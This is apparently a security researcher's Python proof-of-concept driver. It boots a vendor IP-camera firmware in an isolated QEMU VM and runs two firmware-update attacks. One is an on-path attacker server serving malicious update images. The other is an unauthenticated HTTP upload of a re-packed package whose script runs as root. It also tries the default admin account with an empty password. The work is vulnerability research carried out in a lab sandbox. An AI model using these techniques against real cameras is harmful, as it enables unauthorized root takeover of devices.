#!/usr/bin/env python3
"""B15-09 PoC driver: boot the vendor A1D-504-S1.06.18-AC rootfs in qemu-system-arm (QEMU virt + Debian 6.1
armmp kernel, TCG) and run the firmware-update PoC against the vendor's unmodified update chain.

usage: run_vm_poc.py <poc_dir> <out_dir> <initramfs.cpio.gz> [serial-save]

- one VM at a time. Run it inside a loopback-only network namespace:
      unshare -Urn sh -c 'ip link set lo up; exec python3 -I run_vm_poc.py <poc_dir> <out_dir> <initramfs.cpio.gz>'
  There the guest's QEMU user network has exactly one reachable peer: the stand-in HTTP server on the
  namespace's 127.0.0.1:80 (the slirp host address 10.0.2.2 in the guest). It plays the on-path attacker
  answering the camera's plaintext-HTTP requests. The namespace has no route, so nothing else - neither
  the host network nor the Internet - can be reached. Inbound: 127.0.0.1:<port> -> guest TCP 80
  (vendor aistreamer, guest address 10.0.2.15).
- steps: boot -> HTTP entry probes (CHECK_NEW_FIRMWARE without / with the factory default account)
         -> PoC 1: online upgrade chain (auto_check_new_fw -> fw_auto_upgrade -> firmware save 1)
         -> PoC 2: unauthenticated HTTP upload of the re-packed vendor package (FIRMWARE_SAVE ->
              aistreamer -> firmware save -> package script as root -> reboot)
         -> optional "serial-save": the updater command typed on the serial console instead
- helper scripts live in the guest under /lab (see build_initramfs.py); serial lines are kept short.
"""
import hashlib, http.server, re, shlex, signal, socket, subprocess as sp, sys, threading, time
from pathlib import Path

poc, out, CPIO = Path(sys.argv[1]).resolve(), Path(sys.argv[2]).resolve(), Path(sys.argv[3]).resolve()
out.mkdir(parents=True, exist_ok=True)
K = Path.home() / 'datasets/kernels/arm_virt/vmlinuz-6.1.0-50-armmp'
DEADLINE = 900
INDEX = (poc / 'evil_index.txt').read_bytes()
IMAGE = (poc / 'evil_auto.upg').read_bytes()
UPKG_NAME = 'A1D-504-S1.06.18-AC-pwned.upg'
print('auto image %d bytes sha256 %s' % (len(IMAGE), hashlib.sha256(IMAGE).hexdigest()))
print('index      %d bytes sha256 %s' % (len(INDEX), hashlib.sha256(INDEX).hexdigest()))

srv_log = (out / 'http_server.log').open('w')
lock = threading.Lock()
requests = []          # (path, host) pairs served so far


def slog(*a):
    with lock:
        srv_log.write(time.strftime('%FT%T') + ' ' + ' '.join(str(x) for x in a) + '\n')
        srv_log.flush()


class StandIn(http.server.BaseHTTPRequestHandler):
    """The on-path attacker's / stand-in download server (the slirp host address 10.0.2.2:80 in the guest)."""
    protocol_version = 'HTTP/1.1'

    def log_message(self, *a):
        pass

    def do_GET(self):
        body = INDEX if 'id=5927' in self.path else IMAGE
        with lock:
            requests.append((self.path, self.headers.get('Host')))
        slog('stand-in server: %s %s %s | request headers: %s' % (self.command, self.path, self.request_version,
                                                                 dict(self.headers.items())))
        slog('stand-in server:   -> 200 OK, %d bytes, sha256 %s' % (len(body), hashlib.sha256(body).hexdigest()))
        # status line + headers + body in ONE write: the vendor BusyBox wget in this firmware stalls when the
        # body comes in a second TCP segment (seen with headers and body written separately)
        head = ('HTTP/1.1 200 OK\r\nContent-Type: application/octet-stream\r\nContent-Length: %d\r\n'
                'Connection: close\r\n\r\n' % len(body)).encode()
        self.connection.sendall(head + body)
        self.close_connection = True


# Isolation: this driver must run inside a loopback-only network namespace ("unshare -Urn"). There the
# guest can reach exactly one peer - the stand-in server on the namespace's 127.0.0.1:80 - and nothing
# else: the namespace has no route, so neither the host network nor the Internet is reachable.
routes = [l for l in Path('/proc/net/route').read_text().splitlines()[1:] if l.strip()]
assert not routes, 'refusing to run outside a route-less network namespace: %r' % routes
srv = http.server.ThreadingHTTPServer(('127.0.0.1', 80), StandIn)
srv.daemon_threads = True
threading.Thread(target=srv.serve_forever, daemon=True).start()
slog('stand-in HTTP server listening on 127.0.0.1:80 inside the route-less network namespace')

with socket.socket() as s:
    s.bind(('127.0.0.1', 0))
    hp = s.getsockname()[1]
cmd = ['qemu-system-arm', '-name', 'B15-09-poc', '-M', 'virt,highmem=off', '-cpu', 'cortex-a15', '-accel', 'tcg',
       '-m', '768M', '-smp', '1', '-no-reboot', '-display', 'none', '-monitor', 'none', '-serial', 'stdio',
       '-kernel', str(K), '-initrd', str(CPIO),
       '-append', 'mem=768M console=ttyAMA0,115200 rdinit=/lab/labinit panic=0 loglevel=4',
       '-netdev', ('user,id=n0,restrict=off,net=10.0.2.0/24,dhcpstart=10.0.2.15,'
                   'hostfwd=tcp:127.0.0.1:%d-10.0.2.15:80' % hp),
       '-device', 'virtio-net-device,netdev=n0,mac=52:54:00:15:09:03']
(out / 'qemu.cmd').write_text(shlex.join(cmd) + '\n')
(out / 'http_probes.txt').write_bytes(b'')
runlog = (out / 'run.log').open('w')
start = time.monotonic()


def log(*a):
    line = '%s %7.2fs ' % (time.strftime('%FT%T'), time.monotonic() - start) + ' '.join(str(x) for x in a)
    runlog.write(line + '\n')
    runlog.flush()
    print(line, flush=True)


def stop(*a):
    raise SystemExit(128 + a[0])


for sig in (signal.SIGHUP, signal.SIGTERM, signal.SIGINT):
    signal.signal(sig, stop)


def curl(label, method, path, headers=(), body_file=None, auth=None, maxtime=75):
    """auth: None | 'digest' | 'basic' - the factory default account admin / empty password
    (etc/default/default.conf:4 "ACCOUNT_USER0='admin,'"), which is what the vendor browser code uses."""
    args = ['curl', '-q', '--noproxy', '*', '--connect-timeout', '2', '--http1.1', '-i', '-sS', '-H', 'Expect:',
            '-H', 'Connection: close', '--max-time', str(maxtime), f'http://127.0.0.1:{hp}{path}']
    if method == 'POST':
        args += ['-X', 'POST']
    for h in headers:
        args += ['-H', h]
    if auth:
        args += ['--' + auth, '-u', 'admin:']
    if body_file:
        args += ['--data-binary', '@' + str(body_file)]
    t0 = time.monotonic()
    ret = sp.run(args, capture_output=True)
    with (out / 'http_probes.txt').open('ab') as f:
        f.write((f'\n--- {label} t={t0 - start:.2f}s ---\n$ ' + shlex.join(args) + '\n').encode())
        f.write(ret.stdout if len(ret.stdout) < 40000 else ret.stdout[:40000] + b'\n[truncated]\n')
        f.write(ret.stderr)
        f.write(f'\n[curl exit {ret.returncode}]\n'.encode())
    (out / f'{label}.http').write_bytes(ret.stdout if len(ret.stdout) < 200000 else ret.stdout[:200000])
    (out / f'{label}.stderr').write_bytes(ret.stderr)
    m = re.match(rb'HTTP/\d\.\d (\d+)', ret.stdout)
    status = m.group(1).decode() if m else None
    log('http', label, 'curl_exit', ret.returncode, 'status', status, 'bytes', len(ret.stdout),
        f'{time.monotonic() - t0:.1f}s')
    return ret.returncode, status, ret.stdout


clog = out / 'console.log'
with clog.open('wb') as serial, runlog:
    log('qemu start', 'host_port', hp, 'firmware A1D-504-S1.06.18-AC', 'kernel', K.name)
    vm = sp.Popen(cmd, stdin=sp.PIPE, stdout=serial, stderr=sp.STDOUT)
    (out / 'qemu.pid').write_text(str(vm.pid) + '\n')

    def send(s):
        if vm.poll() is None:
            log('serial:', s)
            vm.stdin.write((s + '\n').encode())
            vm.stdin.flush()

    def wait_for(pattern, timeout):
        frm = len(clog.read_bytes()) if clog.exists() else 0
        until = min(time.monotonic() + timeout, start + DEADLINE)
        while time.monotonic() < until:
            if vm.poll() is not None:
                return None
            m = re.search(pattern, clog.read_bytes()[frm:])
            if m:
                return m
            time.sleep(0.25)
        return None

    def idle(t):
        until = min(time.monotonic() + t, start + DEADLINE)
        while time.monotonic() < until and vm.poll() is None:
            time.sleep(0.2)

    def served(pattern):
        return any(re.search(pattern, p or '') for p, _ in requests)

    def stub_calls():
        return len(re.findall(rb'\[STUB nandwrite\] dev=/dev/mtd\d source=stdin', clog.read_bytes()))

    def sh(cmd, tag, timeout=20):
        """short serial command; the typed marker text differs from the printed one"""
        send(cmd + f'; echo {tag}-D$((1))ONE')
        ok = wait_for(rb'\r?\n' + tag.encode() + rb'-D1ONE\r?\n', timeout) is not None
        log('serial:', cmd, '->', 'ok' if ok else 'TIMEOUT')
        return ok

    try:
        m = wait_for(rb'httpd started on 80', 240)
        log('vendor aistreamer: httpd started on 80', 'seen' if m else 'TIMEOUT')
        for _ in range(8):
            send('echo LAB-READ""Y-$((6*7)); cat /etc/default/firmware_version.conf')
            m = wait_for(rb'LAB-READY-42\r?\nFIRMWARE_VERSION=.A1D-504-S1\.06\.18-AC.', 10)
            if m:
                break
            idle(3)
        log('serial root shell ready, running firmware', bool(m))
        if not m:
            raise SystemExit('no serial shell')
        sh('sh /lab/poc_net.sh', 'NET', 20)
        ok = False
        while time.monotonic() - start < min(DEADLINE, 330) and vm.poll() is None:
            r = sp.run(['curl', '-q', '--noproxy', '*', '--connect-timeout', '1', '--max-time', '3', '-s', '-o', '/dev/null',
                        '-w', '%{http_code}', f'http://127.0.0.1:{hp}/'], capture_output=True)
            if r.returncode == 0 and r.stdout == b'200':
                ok = True
                break
            idle(1)
        log('vendor aistreamer answers GET / with 200:', ok)
        curl('root', 'GET', '/')
        sh('sh /lab/poc_state.sh 0', 'ST0', 40)

        # HTTP entry: the GET that WebUI/setup/setup_maintain_firmware-upgrade.html:103 sends
        U = '/cgi-bin/update?USER=admin&PWD=&CHECK_NEW_FIRMWARE'
        curl('http_check_new_fw_nocreds', 'GET', U)
        curl('http_check_new_fw_default_digest', 'GET', U, auth='digest')
        curl('http_check_new_fw_default_basic', 'GET', U, auth='basic')
        log('stand-in server received an index request after the HTTP attempts:', served('id=5927'))

        # PoC 1: online upgrade chain, the two commands aistreamer issues for CHECK_NEW_FIRMWARE / FIRMWARE_NETWORK
        log('--- PoC 1: online upgrade chain (auto_check_new_fw -> fw_auto_upgrade -> firmware save 1)')
        send('sh /lab/poc_auto.sh; echo AU""TO-D$((1))ONE')
        m = wait_for(rb'### AUTO-DONE-1', 240)
        log('poc_auto.sh finished', bool(m), '| stand-in server got index request:', served('id=5927'),
            '| image request:', served('evil_auto.upg'), '| nandwrite stub calls:', stub_calls())
        idle(3)
        sh('sh /lab/poc_state.sh 1', 'ST1', 120)

        if len(sys.argv) > 4 and sys.argv[4] == 'serial-save':
            # optional PoC 2a: the same command aistreamer issues, typed on the serial console (needs the package
            # carried in the initramfs: 6th argument of build_initramfs.py). The HTTP entry below is the real path.
            log('--- PoC 2a: re-packed vendor package, "firmware save 0 <upload> 0" (command from the serial console)')
            n0 = stub_calls()
            send('sh /lab/poc_upload.sh; echo UP""LOAD-D$((1))ONE')
            m = wait_for(rb'### UPLOAD-DONE-1', 540)
            log('poc_upload.sh finished', bool(m), '| nandwrite stub calls before/after:', n0, stub_calls())
            idle(3)
            sh('sh /lab/poc_state.sh 2', 'ST2', 200)

        # PoC 2: the real HTTP entry - browser-style multipart POST of the re-packed vendor package, WITHOUT any
        # credentials, to /cgi-bin/cmd/update?FIRMWARE_SAVE (field URL_FIRMWARE_IMAGE, as in
        # WebUI/setup/setup_maintain_firmware-file_frame.html). aistreamer stores the file, runs
        # "/etc/init.d/firmware save 1 /var/www/images/tmp/u<pid> 0" and then reboots the camera.
        log('--- PoC 2: unauthenticated HTTP upload of the re-packed vendor package (update?FIRMWARE_SAVE)')
        UPKG = (poc / UPKG_NAME).read_bytes()
        bd = b'----PoCBoundaryB1509'
        body = (b'--' + bd + b'\r\nContent-Disposition: form-data; name="URL_FIRMWARE_IMAGE"; filename="' + UPKG_NAME.encode() +
                b'"\r\nContent-Type: application/octet-stream\r\n\r\n' + UPKG + b'\r\n--' + bd + b'--\r\n')
        (out / 'upload_body.bin').write_bytes(body)
        log('upload body %d bytes, package sha256 %s' % (len(body), hashlib.sha256(UPKG).hexdigest()))
        mark = len(clog.read_bytes())
        rc, st, raw = curl('http_upload_nocreds', 'POST', '/cgi-bin/cmd/update?FIRMWARE_SAVE',
                           ['Content-Type: multipart/form-data; boundary=' + bd.decode()], out / 'upload_body.bin', maxtime=480)
        t_end = min(time.monotonic() + 420, start + DEADLINE - 5)      # aistreamer may print it before replying
        m = None
        while time.monotonic() < t_end and vm.poll() is None:
            m = re.search(rb'\[PAYLOAD-B15-09\] fw_upg_patch\.sh from the attacker package is executing[^\r\n]*',
                          clog.read_bytes()[mark:])
            if m:
                break
            time.sleep(0.5)
        log('payload of the HTTP-uploaded package printed on the console:', m.group(0).decode() if m else 'NOT SEEN')
        m = re.search(rb'started by parent pid \d+: (/bin/sh /etc/init.d/firmware save \d+ \S+ \d+)', clog.read_bytes()[mark:])
        log('updater invocation (parent of the payload, from /proc):', m.group(1).decode() if m else 'NOT SEEN')
        m = re.search(rb'\[STUB nandwrite\] dev=/dev/mtd\d source=stdin bytes=\d+ sha256=[0-9a-f]+', clog.read_bytes()[mark:])
        log('images streamed into nandwrite by the updater:', len(re.findall(rb'\[STUB nandwrite\] dev=/dev/mtd\d source=stdin bytes=\d+ sha256=[0-9a-f]+', clog.read_bytes()[mark:])))
        send('sh /lab/poc_state.sh 3; echo ST""3-D$((1))ONE')
        m = wait_for(rb'### END-STATE-3|\[state\] MARKER /var/run/PWNED_HTTP_UPLOAD[^\r\n]*', 120)
        log('state 3 dump:', m.group(0).decode() if m else 'TIMEOUT (guest rebooted?)', '| vm running:', vm.poll() is None)
        idle(8)
    finally:
        srv.shutdown()
        srv_log.close()
        if vm.poll() is None:
            vm.terminate()
            try:
                vm.wait(timeout=8)
            except sp.TimeoutExpired:
                vm.kill()
                vm.wait()
        log('qemu exit', vm.returncode)
        s = sp.run(['pgrep', '-a', 'qemu-system'], stdout=sp.PIPE)
        lines = [b' '.join(l.split()[:3]) for l in s.stdout.splitlines()]
        (out / 'after-qemu.txt').write_bytes(b'\n'.join(lines) + b'\n')
        log('pgrep -a qemu-system after run (pid program name):', [l.decode() for l in lines])
